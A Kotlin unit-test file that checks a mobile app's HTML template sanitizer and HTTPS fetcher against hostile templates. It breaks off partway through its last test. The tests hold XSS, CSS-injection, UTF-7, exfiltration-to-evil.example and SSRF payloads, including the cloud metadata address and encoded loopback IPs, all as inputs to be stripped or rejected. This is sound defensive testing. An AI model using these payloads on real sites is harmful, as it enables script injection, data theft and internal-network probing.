package io.github.cfmulti.cf_multi.ui.template

import io.github.cfmulti.cf_multi.core.InMemoryKvStore
import java.io.IOException
import java.net.InetAddress
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertNotNull
import org.junit.Assert.assertNull
import org.junit.Assert.assertTrue
import org.junit.Test

/**
 * Attack-vector tests for the template system: templates are untrusted
 * input. Pure JVM (no Robolectric) — sanitizer/fetcher/store/state machine
 * have no Android dependencies. Mirrored by a local kotlinc harness.
 */
class TemplateSystemTest {

    private fun data(vararg pairs: Pair<String, String>): TemplateData =
        TemplateData.from(mapOf(*pairs)).first

    private fun render(src: String, d: TemplateData = data("note" to "hi")): RenderedTemplate =
        TemplateSanitizer.render(src, d)

    // ---- active content -------------------------------------------------

    @Test fun scriptStrippedWithSubtree() {
        val r = render("<div>ok</div><script>alert(1)</script><p>after</p>")
        assertFalse(r.html.contains("alert"))
        assertFalse(r.html.contains("<script"))
        assertTrue(r.html.contains("ok") && r.html.contains("after"))
        assertTrue("script" in r.report.strippedTags)
    }

    @Test fun eventHandlersStripped() {
        val r = render("<div onclick=\"x()\" onmouseover='y()'>t</div><img src=\"x\" onerror=\"pwn()\">")
        assertFalse(r.html.contains("onclick"))
        assertFalse(r.html.contains("onerror"))
        assertFalse(r.html.contains("pwn"))
    }

    @Test fun javascriptHrefStrippedIncludingEntityEncoded() {
        for (href in listOf(
            "javascript:alert(1)", "JaVaScRiPt:alert(1)",
            "java&#115;cript:alert(1)", " javascript:alert(1)",
            "vbscript:msgbox", "data:text/html,<script>alert(1)</script>",
            "//evil.example/x", "http://example.com/",
        )) {
            val r = render("<a href=\"$href\">x</a>")
            assertFalse("href=$href -> ${r.html}", r.html.contains("href="))
        }
        val ok = render("<a href=\"https://example.com/t\">x</a><a href=\"#frag\">y</a>")
        assertTrue(ok.html.contains("href=\"https://example.com/t\""))
        assertTrue(ok.html.contains("rel=\"noopener noreferrer\""))
        assertTrue(ok.html.contains("href=\"#frag\""))
    }

    @Test fun iframeObjectEmbedFormBaseMetaStripped() {
        val r = render(
            "<meta http-equiv=\"refresh\" content=\"0;url=https://evil.example\">" +
                "<base href=\"https://evil.example/\">" +
                "<iframe src=\"https://evil.example\"></iframe>" +
                "<object data=\"x.swf\"></object><embed src=\"x.swf\">" +
                "<form action=\"https://evil.example\"><input name=\"pw\"></form>" +
                "<p>keep</p>",
        )
        for (bad in listOf("refresh", "evil.example", "<iframe", "<object", "<embed", "<form", "<input", "<base")) {
            assertFalse("$bad in ${r.html}", r.html.contains(bad))
        }
        assertTrue(r.html.contains("keep"))
        // Our own CSP meta is present; template meta is not.
        assertTrue(r.html.contains("default-src 'none'"))
    }

    @Test fun srcdocFormactionXlinkStripped() {
        val r = render(
            "<div srcdoc=\"<script>1</script>\" formaction=\"https://evil.example\" " +
                "xlink:href=\"javascript:1\" xmlns:xlink=\"urn:x\">t</div>",
        )
        assertFalse(r.html.contains("srcdoc"))
        assertFalse(r.html.contains("formaction"))
        assertFalse(r.html.contains("xlink"))
    }

    @Test fun svgAndMathDropped() {
        val r = render("<svg><a xlink:href=\"javascript:1\"><text>x</text></a></svg><math><mi>x</mi></math><p>k</p>")
        assertFalse(r.html.contains("<svg"))
        assertFalse(r.html.contains("javascript"))
        assertTrue(r.html.contains("k"))
    }

    @Test fun linkStylesheetDropped() {
        val r = render("<link rel=\"stylesheet\" href=\"https://evil.example/x.css\"><p>k</p>")
        assertFalse(r.html.contains("evil.example"))
        assertFalse(r.html.contains("<link"))
    }

    @Test fun remoteImgDroppedDataImgKept() {
        val remote = render("<img src=\"https://evil.example/track.gif?note={{note}}\" alt=\"a\">")
        assertFalse(remote.html.contains("evil.example"))
        assertFalse(remote.html.contains("src="))
        val dataImg = render("<img src=\"data:image/png;base64,iVBORw0KGgo=\" alt=\"a\">")
        assertTrue(dataImg.html.contains("data:image/png;base64,iVBORw0KGgo="))
        val svgImg = render("<img src=\"data:image/svg+xml;base64,PHN2Zz4=\">")
        assertFalse(svgImg.html.contains("svg+xml"))
    }

    // ---- CSS ------------------------------------------------------------

    @Test fun cssImportExternalUrlExpressionStripped() {
        val r = render(
            "<style>@import url(https://evil.example/x.css);" +
                ".a{background:url(https://evil.example/t.gif);color:red}" +
                ".b{width:expression(alert(1))}" +
                ".c{behavior:url(x.htc);-moz-binding:url(x.xml)}" +
                "@font-face{font-family:x;src:url(https://evil.example/f.woff)}" +
                ".d{color:blue}</style><div class=\"a d\">t</div>",
        )
        assertFalse(r.html.contains("evil.example"))
        assertFalse(r.html.contains("@import"))
        assertFalse(r.html.contains("expression"))
        assertFalse(r.html.contains("behavior"))
        assertFalse(r.html.contains("@font-face"))
        assertTrue(r.html.contains("color:red"))
        assertTrue(r.html.contains("color:blue"))
    }

    @Test fun cssDataImageUrlKept() {
        val r = render("<style>.a{background-image:url(data:image/png;base64,iVBORw0KGgo=)}</style><div class=\"a\">t</div>")
        assertTrue(r.html.contains("data:image/png;base64,iVBORw0KGgo="))
    }

    @Test fun cssFixedRewrittenAndZIndexDropped() {
        val r = render("<div style=\"position:fixed;top:0;z-index:99999;color:red\">t</div>")
        assertTrue(r.html.contains("position:static"))
        assertFalse(r.html.contains("fixed"))
        assertFalse(r.html.contains("z-index"))
        assertTrue(r.html.contains("color:red"))
    }

    @Test fun cssUnknownPropertyDroppedMediaKept() {
        val r = render(
            "<style>@media (max-width:600px){.a{color:green;made-up-prop:1}}" +
                ".b{color:red}</style><div class=\"a\">t</div>",
        )
        assertTrue(r.html.contains("@media (max-width:600px)"))
        assertTrue(r.html.contains("color:green"))
        assertFalse(r.html.contains("made-up-prop"))
    }

    @Test fun styleBreakoutImpossible() {
        val r = render("<style>.a{color:red}</style><script>alert(1)</script><p>k</p>")
        assertFalse(r.html.contains("alert"))
        assertTrue(r.html.contains("color:red"))
    }

    // ---- placeholders ---------------------------------------------------

    @Test fun placeholderValueEscaped() {
        val d = data("note" to "<script>alert(1)</script>\"'&")
        val r = render("<div>{{note}}</div>", d)
        assertFalse(r.html.contains("<script>alert"))
        assertTrue(r.html.contains("&lt;script&gt;alert(1)&lt;/script&gt;"))
    }

    @Test fun placeholderInValueNotRescanned() {
        val d = data("note" to "{{email}}", "email" to "a@b.example")
        val r = render("<div>{{note}}</div>", d)
        assertTrue(r.html.contains("{{email}}"))
        assertFalse(r.html.contains("a@b.example"))
    }

    @Test fun unknownAndSecretPlaceholdersEmptyAndReported() {
        val r = render("<div>[{{token}}][{{cookie}}][{{password}}][{{nope}}]</div>")
        assertTrue(r.html.contains("[][][][]"))
        assertEquals(
            setOf("token", "cookie", "password", "nope"),
            r.report.unknownPlaceholders.toSet(),
        )
    }

    @Test fun placeholderInAttributeNeverSubstituted() {
        val d = data("note" to "x\" onclick=\"pwn()")
        val r = render("<div title=\"{{note}}\">t</div>", d)
        assertFalse(r.html.contains("onclick"))
        assertFalse(r.html.contains("title="))
    }

    @Test fun dataAllowlistDropsSecretsAndBadNumbers() {
        val (d, dropped) = TemplateData.from(
            mapOf(
                "note" to "n", "token" to "SECRET", "cookie" to "c",
                "workersUsed" to "123", "workersLimit" to "1;drop",
                "quotaPercent" to "42%",
            ),
        )
        assertEquals(setOf("token", "cookie", "workersLimit"), dropped.toSet())
        assertEquals("123", d.values["workersUsed"])
        assertNull(d.values["token"])
    }

    @Test fun malformedHtmlStillWellFormed() {
        val r = render("<div><span>unclosed<p>para</div> stray </b> < 3")
        assertTrue(r.html.contains("unclosed"))
        assertTrue(r.html.endsWith("</body></html>"))
        assertFalse(r.html.contains("</b>"))
    }

    // ---- fetch policy ---------------------------------------------------

    private fun transport(vararg responses: RawResponse): TemplateTransport {
        val queue = ArrayDeque(responses.toList())
        return TemplateTransport { queue.removeFirst() }
    }

    private fun ok(body: String, ct: String? = "text/html") =
        RawResponse(200, ct, null, body.toByteArray(Charsets.UTF_8))

    @Test fun httpFetchRejected() {
        val r = TemplateFetcher.fetch("http://example.com/t.html", transport(ok("<p>x</p>")))
        assertTrue(r is TemplateFetchResult.Rejected)
    }

    @Test fun redirectToHttpRejectedHttpsRedirectOk() {
        val toHttp = TemplateFetcher.fetch(
            "https://example.com/t",
            transport(RawResponse(302, null, "http://example.com/t", ByteArray(0))),
        )
        assertTrue(toHttp is TemplateFetchResult.Rejected)
        val toHttps = TemplateFetcher.fetch(
            "https://example.com/t",
            transport(
                RawResponse(302, null, "/t2", ByteArray(0)),
                ok("<p>hi</p>"),
            ),
        )
        assertTrue(toHttps is TemplateFetchResult.Ok)
    }

    @Test fun oversizeAndBadContentTypeRejected() {
        val big = ByteArray(TemplateLimits.MAX_SOURCE_BYTES + 1) { 'a'.code.toByte() }
        val r1 = TemplateFetcher.fetch(
            "https://example.com/t",
            transport(RawResponse(200, "text/html", null, big)),
        )
        assertTrue(r1 is TemplateFetchResult.Rejected)
        val r2 = TemplateFetcher.fetch(
            "https://example.com/t",
            transport(ok("<p>x</p>", ct = "application/octet-stream")),
        )
        assertTrue(r2 is TemplateFetchResult.Rejected)
    }

    @Test fun shaPinMismatchRejectedMatchOk() {
        val body = "<p>hi</p>".toByteArray(Charsets.UTF_8)
        val sha = TemplateFetcher.sha256Hex(body)
        val bad = TemplateFetcher.validateBody(body, "https://e.example", pinnedSha256 = "0".repeat(64))
        assertTrue(bad is TemplateFetchResult.Rejected)
        val good = TemplateFetcher.validateBody(body, "https://e.example", pinnedSha256 = sha)
        assertTrue(good is TemplateFetchResult.Ok)
        assertEquals(sha, (good as TemplateFetchResult.Ok).candidate.sha256)
    }

    @Test fun credentialUrlRejected() {
        val r = TemplateFetcher.fetch("https://user:pass@example.com/t", transport(ok("<p>x</p>")))
        assertTrue(r is TemplateFetchResult.Rejected)
    }

    // ---- store + lifecycle ----------------------------------------------

    private fun candidate(html: String): TemplateCandidate =
        (TemplateFetcher.validateBody(html.toByteArray(Charsets.UTF_8), "https://e.example/t")
            as TemplateFetchResult.Ok).candidate

    @Test fun previewDoesNotEnableEnableIsExplicit() {
        val kv = InMemoryKvStore()
        val mgr = TemplateManager(TemplateStore(kv))
        val d = data("note" to "n")
        mgr.stage(candidate("<div>CUSTOM {{note}}</div>"))
        val preview = mgr.preview(d)
        assertNotNull(preview)
        assertTrue(preview!!.html.contains("CUSTOM"))
        // Preview alone must not change the enabled template.
        assertEquals(BUILTIN_TEMPLATE_ID, mgr.renderEnabled(d).templateId)
        assertTrue(mgr.enableStaged())
        val enabled = mgr.renderEnabled(d)
        assertFalse(enabled.usedFallback)
        assertTrue(enabled.rendered.html.contains("CUSTOM"))
        // Rollback returns to builtin.
        mgr.rollbackToBuiltin()
        assertEquals(BUILTIN_TEMPLATE_ID, mgr.renderEnabled(d).templateId)
    }

    @Test fun fallbackRenderWhenNothingEnabled() {
        val mgr = TemplateManager(TemplateStore(InMemoryKvStore()))
        val out = mgr.renderEnabled(data("note" to "hello", "workersUsed" to "5", "workersLimit" to "100"))
        assertEquals(BUILTIN_TEMPLATE_ID, out.templateId)
        assertTrue(out.rendered.html.contains("hello"))
        assertTrue(out.rendered.html.contains("5 / 100"))
    }

    @Test fun corruptStoreFailsClosedToBuiltin() {
        val kv = InMemoryKvStore()
        kv.write(TemplateStore.KEY, "{not json")
        val mgr = TemplateManager(TemplateStore(kv))
        assertEquals(BUILTIN_TEMPLATE_ID, mgr.renderEnabled(data()).templateId)
        // Tampered body (sha mismatch vs stored pin) also fails closed.
        val c = candidate("<div>CUSTOM</div>")
        TemplateStore(kv).save(TemplateState(enabledId = c.id, custom = c))
        val tampered = kv.read(TemplateStore.KEY)!!.replace("CUSTOM", "PWNED!")
        kv.write(TemplateStore.KEY, tampered)
        val out = mgr.renderEnabled(data("note" to "n"))
        assertEquals(BUILTIN_TEMPLATE_ID, out.templateId)
        assertFalse(out.rendered.html.contains("PWNED"))
    }

    @Test fun oversizeRenderRejected() {
        val big = "<p>" + "a".repeat(TemplateLimits.MAX_SOURCE_BYTES) + "</p>"
        try {
            TemplateSanitizer.render(big, data())
            throw AssertionError("expected oversize rejection")
        } catch (e: IllegalArgumentException) {
            // expected
        }
    }

    // ---- encoding -------------------------------------------------------

    private fun rejectedBody(body: ByteArray): Boolean =
        TemplateFetcher.validateBody(body, "https://e.example/t") is TemplateFetchResult.Rejected

    @Test fun bomAndControlBytesRejected() {
        val html = "<p>hi</p>".toByteArray(Charsets.UTF_8)
        assertTrue(rejectedBody(byteArrayOf(0xEF.toByte(), 0xBB.toByte(), 0xBF.toByte()) + html))
        assertTrue(rejectedBody(byteArrayOf(0xFF.toByte(), 0xFE.toByte()) + html)) // UTF-16LE
        assertTrue(rejectedBody(byteArrayOf(0xFE.toByte(), 0xFF.toByte()) + html)) // UTF-16BE
        assertTrue(rejectedBody(byteArrayOf(0xFF.toByte(), 0xFE.toByte(), 0, 0) + html)) // UTF-32LE
        assertTrue(rejectedBody(byteArrayOf(0, 0, 0xFE.toByte(), 0xFF.toByte()) + html)) // UTF-32BE
        assertTrue(rejectedBody("<p>a\u0000b</p>".toByteArray(Charsets.UTF_8))) // NUL
        assertTrue(rejectedBody("<p>a\u0007b</p>".toByteArray(Charsets.UTF_8))) // BEL
        assertTrue(rejectedBody("<p>a\u001Bb</p>".toByteArray(Charsets.UTF_8))) // ESC
        assertTrue(rejectedBody("<p>a\u007Fb</p>".toByteArray(Charsets.UTF_8))) // DEL
        assertTrue(rejectedBody("<p>a\u0085b</p>".toByteArray(Charsets.UTF_8))) // C1 NEL
        assertFalse(rejectedBody("<p>tab\tnewline\ncr\r\nok</p>".toByteArray(Charsets.UTF_8)))
    }

    @Test fun utf7SequencesRejected() {
        for (src in listOf(
            "<p>+ADw-script+AD4-alert(1)+ADw-/script+AD4-</p>",
            "<p>+ACY-amp;</p>", "<p>x+ACI-y</p>", "<p>+ACc-</p>", "<p>+/v8-</p>",
        )) {
            assertTrue(src, rejectedBody(src.toByteArray(Charsets.UTF_8)))
        }
        assertFalse(rejectedBody("<p>a+b and C++ notes</p>".toByteArray(Charsets.UTF_8)))
    }

    @Test fun overlongAndInvalidUtf8Rejected() {
        // Overlong '/', overlong 3-byte, UTF-8-encoded surrogate, >U+10FFFF.
        assertTrue(rejectedBody(byteArrayOf(0xC0.toByte(), 0xAF.toByte())))
        assertTrue(rejectedBody(byteArrayOf(0xE0.toByte(), 0x80.toByte(), 0xAF.toByte())))
        assertTrue(rejectedBody(byteArrayOf(0xED.toByte(), 0xA0.toByte(), 0x80.toByte())))
        assertTrue(rejectedBody(
            byteArrayOf(0xF4.toByte(), 0x90.toByte(), 0x80.toByte(), 0x80.toByte())))
        assertTrue(rejectedBody(byteArrayOf(0x80.toByte()))) // lone continuation
    }

    @Test fun charsetMetaMismatchDropped() {
        val r = render(
            "<meta charset=\"utf-7\"><meta http-equiv=\"Content-Type\" " +
                "content=\"text/html;charset=iso-8859-1\"><p>hi</p>",
        )
        assertTrue(r.html.contains("<meta charset=\"utf-8\">"))
        assertFalse(r.html.contains("utf-7"))
        assertFalse(r.html.contains("iso-8859-1"))
    }

    // ---- entity variants --------------------------------------------------

    @Test fun entityVariantsDecodedForChecksAndReEscaped() {
        assertTrue(render("<p>&#72;&#x49;&#X21;</p>").html.contains("HI!"))
        assertTrue(render("<p>&#72i</p>").html.contains("Hi")) // semicolon-less
        assertTrue(render("<p>&#00072;&#x00049;</p>").html.contains("HI")) // leading zeros
        // Huge / invalid codepoints become U+FFFD, never pass through raw.
        val huge = render("<p>&#999999999999;&#x110000;&#0;&#xD800;</p>")
        assertFalse(huge.html.contains("&#999"))
        assertTrue(huge.html.contains("\uFFFD"))
        // Legacy semicolon-less named entity; &ampx is not an entity.
        assertTrue(render("<p>fish &amp chips</p>").html.contains("fish &amp; chips"))
        assertTrue(render("<p>&ampx</p>").html.contains("&amp;ampx"))
        // Double-encoded stays literal text, decoded exactly once.
        assertTrue(render("<p>&amp;#115;</p>").html.contains("&amp;#115;"))
    }

    @Test fun entityEncodedHrefsRejected() {
        for (href in listOf(
            "java&#115cript:alert(1)", // semicolon-less numeric
            "java&#x73;cript:alert(1)", "java&#X73;cript:alert(1)",
            "java&Tab;script:alert(1)", "jav&NewLine;ascript:alert(1)",
            "&#14;javascript:alert(1)", "java&amp;#115;cript:alert(1)",
            "javascript&colon;alert(1)",
            "https://user:pass@example.com/", "https://example.com%09@evil.example/",
            "https://127.0.0.1/admin", "https://localhost/admin",
        )) {
            val r = render("<a href=\"$href\">x</a>")
            assertFalse("href=$href -> ${r.html}", r.html.contains("href="))
        }
        // Tab inside https scheme is stripped by browsers and by us:
        // canonical https URL is what gets emitted.
        val ok = render("<a href=\"ht&Tab;tps://example.com/\">x</a>")
        val okEntity = render("<a href=\"https&colon;//example.com/\">x</a>")
        assertTrue(okEntity.html.contains("href=\"https://example.com/\""))
        assertTrue(ok.html.contains("href=\"https://example.com/\""))
    }

    @Test fun entityEncodedPlaceholderBracesInAttrStripped() {
        val r = render("<div class=\"&#123;&#123;note}}\">t</div>")
        assertFalse(r.html.contains("class="))
    }

    // ---- CSS escapes / comments / breakout --------------------------------

    @Test fun cssEscapesAndCommentsSeenThrough() {
        val cases = listOf(
            ".a{background:\\75rl(https://evil.example/x)}",
            ".a{background:url(\\68ttps://evil.example/x)}",
            ".a{width:expr/**/ession(alert(1))}",
            ".a{width:\\65xpression(alert(1))}",
            ".a{background:javascript\\:alert(1)}",
            ".a{background-image:image-set(\"https://evil.example/x\" 1x)}",
            ".a{color:red\\3bposition:fixed}",
        )
        for (css in cases) {
            val r = render("<style>$css</style><div class=\"a\">t</div>")
            assertFalse("$css -> ${r.html}", r.html.contains("evil.example"))
            assertFalse("$css -> ${r.html}", r.html.contains("alert"))
            assertFalse("$css -> ${r.html}", r.html.contains("javascript"))
            assertFalse("$css -> ${r.html}", r.html.contains("fixed"))
        }
        val imp = render(
            "<style>@\\69mport \"https://evil.example/x.css\";.a{color:red}</style>" +
                "<div class=\"a\">t</div>",
        )
        assertFalse(imp.html.contains("evil.example"))
        assertFalse(imp.html.contains("@import"))
        assertTrue(imp.html.contains("color:red"))
        // Comment-merged property and escaped position value.
        val merged = render("<div style=\"col/**/or:red;position:fi\\78 ed\">t</div>")
        assertTrue(merged.html.contains("color:red"))
        assertTrue(merged.html.contains("position:static"))
        val escProp = render("<div style=\"\\70osition:fixed\">t</div>")
        assertTrue(escProp.html.contains("position:static"))
        assertFalse(escProp.html.contains("fixed"))
    }

    @Test fun styleBreakoutVariantsAndCdata() {
        for (closer in listOf("</style>", "</style >", "</style\t>", "</STYLE foo=bar>")) {
            val r = render("<style>.a{color:red}$closer<script>alert(1)</script><p>k</p>")
            assertFalse("$closer -> ${r.html}", r.html.contains("alert"))
            assertTrue(r.html.contains("color:red"))
        }
        val cdata = render(
            "<style><![CDATA[.a{color:red}]]>.b{color:blue}</style><div class=\"b\">t</div>",
        )
        assertFalse(cdata.html.contains("color:red"))
        assertTrue(cdata.html.contains("color:blue"))
        val cdo = render("<style><!-- .a{color:red} --></style><div class=\"a\">t</div>")
        assertTrue(cdo.html.contains("color:red"))
    }

    // ---- placeholder second injection --------------------------------------

    @Test fun placeholderValuesNeverRescanned() {
        val d = data("note" to "{{token}} <script>alert(1)</script> {{note}}", "email" to "a@b.example")
        val r = render("<div>{{note}}</div>", d)
        assertTrue(r.html.contains("{{token}}"))
        assertTrue(r.html.contains("&lt;script&gt;"))
        assertFalse(r.html.contains("a@b.example"))
        assertEquals(emptyList<String>(), r.report.unknownPlaceholders)
        // Triple braces: inner placeholder substitutes, outer braces literal.
        val triple = render("<div>{{{note}}}</div>", data("note" to "N"))
        assertTrue(triple.html.contains("{N}"))
    }

    @Test fun placeholderInClassStyleHrefNeverSubstituted() {
        val d = data("note" to "SECRETVAL")
        val r = render(
            "<div class=\"{{note}}\" style=\"color:{{note}}\">t</div>" +
                "<a href=\"https://e.example/{{note}}\">x</a>" +
                "<style>.a{color:{{note}}}</style>",
            d,
        )
        assertFalse(r.html.contains("SECRETVAL"))
        assertFalse(r.html.contains("class="))
        assertFalse(r.html.contains("href="))
    }

    @Test fun duplicateAttrsFirstWinsAndRawTextTagsDropped() {
        val r = render(
            "<a href=\"https://example.com/\" href=\"javascript:alert(1)\">x</a>" +
                "<plaintext><p>gone</p>",
        )
        assertTrue(r.html.contains("href=\"https://example.com/\""))
        assertFalse(r.html.contains("javascript"))
        assertFalse(r.html.contains("gone"))
        val xmp = render("<xmp><script>alert(1)</script></xmp><p>k</p>")
        assertFalse(xmp.html.contains("alert"))
        assertTrue(xmp.html.contains("k"))
    }

    // ---- redirect / IP literals / DNS guard --------------------------------

    @Test fun redirectLoopCapCredentialsFragmentPrivate() {
        var calls = 0
        val loop = TemplateTransport {
            calls++
            RawResponse(302, null, "/loop", ByteArray(0))
        }
        val r = TemplateFetcher.fetch("https://example.com/t", loop)
        assertTrue(r is TemplateFetchResult.Rejected)
        assertEquals(TemplateLimits.MAX_REDIRECTS + 1, calls)
        for (loc in listOf(
            "https://user:pass@example.com/t", "https://example.com/t#frag",
            "//127.0.0.1/t", "https://[::1]/t", "https://example.com/ t",
            "https:\\\\evil.example\\t",
        )) {
            val rr = TemplateFetcher.fetch(
                "https://example.com/t",
                transport(RawResponse(302, null, loc, ByteArray(0)), ok("<p>x</p>")),
            )
            assertTrue("loc=$loc", rr is TemplateFetchResult.Rejected)
        }
    }

    @Test fun privateIpLiteralHostsRejected() {
        val bad = listOf(
            "127.0.0.1", "127.1", "127.0.1", "0.0.0.0", "0", "10.0.0.1",
            "172.16.0.1", "172.31.255.255", "192.168.1.1", "169.254.169.254",
            "100.64.0.1", "192.0.2.1", "198.51.100.1", "203.0.113.1",
            "224.0.0.1", "255.255.255.255", "2130706433", "3232235521",
            "0x7f000001", "0x7f.1", "0177.0.0.1", "999.1.1.1", "1.2.3.4.5",
            "localhost", "foo.localhost", "printer.local",
            "[::1]", "[::]", "[fe80::1]", "[fd00::1]", "[fc00::1]",
            "[ff02::1]", "[::ffff:127.0.0.1]", "[::ffff:7f00:1]",
            "[64:ff9b::a9fe:a9fe]", "[2001:db8::1]", "[::127.0.0.1]",
            "[fe80::1%25eth0]",
        )
        for (host in bad) {
            assertNotNull(host, TemplateFetcher.validateHttpsUrl("https://$host/t"))
        }
        val good = listOf(
            "example.com", "sub.example.co.uk", "8.8.8.8", "1.1.1.1",
            "172.32.0.1", "100.128.0.1", "[2606:4700:4700::1111]",
            "[::ffff:8.8.8.8]", "example.com.", "example.com:8443",
        )
        for (host in good) {
            assertNull(host, TemplateFetcher.validateHttpsUrl("https://$host/t"))
        }
    }

    @Test fun dnsResolutionGuardRejectsPrivateAnswers() {
        assertTrue(TemplateFetcher.isPublicAddress(InetAddress.getByName("8.8.8.8")))
        assertFalse(TemplateFetcher.isPublicAddress(InetAddress.getByName("192.168.1.1")))
        assertFalse(TemplateFetcher.isPublicAddress(InetAddress.getByName("::1")))
        assertFalse(TemplateFetcher.isPublicAddress(InetAddress.getByName("169.254.169.254")))
        // Resolver seam: private or mixed answers refuse before connecting.
        for (answers in listOf(
            listOf(InetAddress.getByName("127.0.0.1")),
            listOf(InetAddress.getByName("8.8.8.8"), InetAddress.getByName("10.0.0.1")),
            emptyList(),
        )) {
            try {
                HttpsTemplateTransport { answers }.get("https://example.com/t")
                throw AssertionError("expected refusal for $answers")
            } catch (e: IOException) {
                assertFalse(e.message!!.contains("example.com"))
            }
        }
    }

    // ---- DoS caps ------------------------------------------------------------

    @Test fun dosCapsStripWithReportNeverCrash() {
        val deep = render("<b>".repeat(60_000) + "x")
        assertTrue("limit:depth" in deep.report.limits)
        assertTrue(deep.html.endsWith("</body></html>"))
        assertTrue(deep.html.length < 20_000)

        val nodes = render("<p>x</p>".repeat(4_000))
        assertTrue("limit:nodes" in nodes.report.limits)

        val manyAttrs = render(
            "<div class=\"keep\" " + (1..100).joinToString(" ") { "data-a$it=\"v\"" } + ">t</div>",
        )
        assertTrue("limit:attrs" in manyAttrs.report.limits)
        assertTrue(manyAttrs.html.contains("class=\"keep\""))

        val placeholders = render("<div>" + "{{note}}".repeat(600) + "</div>")
        assertTrue("limit:placeholders" in placeholders.report.limits)
        assertTrue(placeholders.html.contains("{{note}}")) // past cap: literal

        val text = render("<p>" + "a".repeat(200_000) + "</p>")
        assertTrue("limit:text" in text.report.limits)
        assertTrue(text.html.length < 140_000)

        val bigAttr = render("<div title=\"" + "a".repeat(3_000) + "\">t</div>")
        assertTrue("limit:attr-value" in bigAttr.report.limits)
        assertFalse(bigAttr.html.contains("title="))

        val bigImg = render(
            "<img src=\"data:image/png;base64," + "A".repeat(140_000) + "\">",
        )
        assertTrue("limit:data-image" in bigImg.report.limits)
        assertFalse(bigImg.html.contains("src="))
    }

    @Test fun cssDosCaps() {
        val rules = render(
            "<style>" + (1..600).joinToString("") { ".c$it{color:red}" } +
                "</style><div>t</div>",
        )
        assertTrue("limit:css-rules" in rules.report.strippedCss)

        val decls = render("<div style=\"" + "color:red;".repeat(1_100) + "\">t</div>")
        assertTrue("limit:css-declarations" in decls.report.strippedCss)

        val selector = render(
            "<style>." + "a".repeat(600) + "{color:red}</style><div>t</div>",
        )
        assertTrue("limit:selector" in selector.report.strippedCss)
        assertFalse(selector.html.contains("color:red"))

        val nested = render(
            "<style>" + "@media screen{".repeat(20) + ".a{color:red}" +
                "}".repeat(20) + "</style><div>t</div>",
        )
        assertTrue("limit:css-nesting" in nested.report.strippedCss)
    }

    // ---- storage integrity ----------------------------------------------------

    @Test fun storageTamperingFailsClosed() {
        val kv = InMemoryKvStore()
        val mgr = TemplateManager(TemplateStore(kv))
        val body = "<div>CUSTOM</div>"
        val sha = TemplateFetcher.sha256Hex(body.toByteArray(Charsets.UTF_8))
        val c = (TemplateFetcher.validateBody(
            body.toByteArray(Charsets.UTF_8), "https://e.example/t", pinnedSha256 = sha,
        ) as TemplateFetchResult.Ok).candidate
        TemplateStore(kv).save(TemplateState(enabledId = c.id, custom = c))
        val good = kv.read(TemplateStore.KEY)!!
        assertEquals(c.id, mgr.renderEnabled(data()).templateId)

        // Pinned-sha mismatch on load drops the custom template.
        kv.write(TemplateStore.KEY, good.replace(
            "\"pinnedSha256\":\"$sha\"", "\"pinnedSha256\":\"" + "0".repeat(64) + "\""))
        assertEquals(BUILTIN_TEMPLATE_ID, mgr.renderEnabled(data()).templateId)
        assertNull(mgr.state().custom)

        // Tampered enabledId: custom survives stored but builtin renders.
        kv.write(TemplateStore.KEY, good.replace(
            "\"enabledId\":\"${c.id}\"", "\"enabledId\":\"custom-000000000000\""))
        assertEquals(BUILTIN_TEMPLATE_ID, mgr.renderEnabled(data()).templateId)
        assertNotNull(mgr.state().custom)

        // Tampered id (both places) drops custom: id must be derived.
        kv.write(TemplateStore.KEY, good.replace(c.id, "custom-aaaaaaaaaaaa"))
        assertNull(mgr.state().custom)

        // Mistyped fields drop custom / fall back.
        kv.write(TemplateStore.KEY, good.replace(
            "\"signatureVerified\":false", "\"signatureVerified\":\"yes\""))
        assertNull(mgr.state().custom)
        kv.write(TemplateStore.KEY, "{\"enabledId\":42,\"custom\":\"nope\"}")
        assertEquals(BUILTIN_TEMPLATE_ID, mgr.renderEnabled(data()).templateId)

        // Duplicate keys are rejected by the JSON parser: fail closed.
        kv.write(TemplateStore.KEY,
            "{\"enabledId\":\"builtin\",\"enabledId\":\"${c.id}\",\"custom\":null}")
        assertEquals(BUILTIN_TEMPLATE_ID, mgr.renderEnabled(data()).templateId)

        // Oversize stored html drops custom without rendering it.
        kv.write(TemplateStore.KEY,
            "{\"enabledId\":\"custom-x\",\"custom\":{\"id\":\"custom-x\"," +
                "\"sourceUrl\":null,\"html\":\"" +
                "a".repeat(TemplateLimits.MAX_SOURCE_BYTES + 1) +
                "\",\"sha256\":\"" + "0".repeat(64) +
                "\",\"pinnedSha256\":null,\"signatureVerified\":false}}")
        assertNull(mgr.state().custom)

        // Unknown fields are tolerated (forward compat), known-good loads.
        kv.write(TemplateStore.KEY, good.replaceFirst("{", "{\"future\":123,"))
        assertEquals(c.id, mgr.renderEnabled(data()).templateId)
    }

    // ---- preview = enable binding ----------------------------------------------

    @Test fun previewBoundEnableRejectsChangedStaged() {
        val mgr = TemplateManager(TemplateStore(InMemoryKvStore()))
        val d = data("note" to "n")
        val first = candidate("<div>FIRST {{note}}</div>")
        val second = candidate("<div>SECOND {{note}}</div>")
        assertTrue(mgr.stage(first))
        val bound = mgr.previewBound(d)
        assertNotNull(bound)
        assertEquals(first.sha256, bound!!.sha256)
        assertEquals(first.sha256, mgr.previewedSha256)
        // Wrong hash refuses and keeps the candidate staged.
        assertFalse(mgr.enableStaged("0".repeat(64)))
        assertNotNull(mgr.stagedCandidate())
        // Re-staging different bytes invalidates the previewed hash.
        assertTrue(mgr.stage(second))
        assertNull(mgr.previewedSha256)
        assertFalse(mgr.enableStaged(first.sha256))
        assertEquals(BUILTIN_TEMPLATE_ID, mgr.renderEnabled(d).templateId)
        // Preview the new bytes, enable with their hash: same bytes render.
        mgr.preview(d)
        assertTrue(mgr.enableStaged(mgr.previewedSha256!!))
        assertTrue(mgr.renderEnabled(d).rendered.html.contains("SECOND"))
    }

    @Test fun stageRejectsHandConstructedInvalidCandidate() {
        val mgr = TemplateManager(TemplateStore(InMemoryKvStore()))
        val forged = candidate("<div>REAL</div>").copy(html = "<div>FORGED</div>")
        assertFalse(mgr.stage(forged))
        assertNull(mgr.preview(data()))
        assertFalse(mgr.enableStaged())
    }

    // ---- log / error redaction ---------------------------------------------------

    @Test fun rejectionReasonsNeverEchoSecrets() {
        val marker = "SECRET-MARKER-123"
        val throwing = TemplateTransport {
            throw RuntimeException("boom $marker https://example.com/?token=$marker")
        }
        val r1 = TemplateFetcher.fetch("https://example.com/t?token=$marker", throwing)
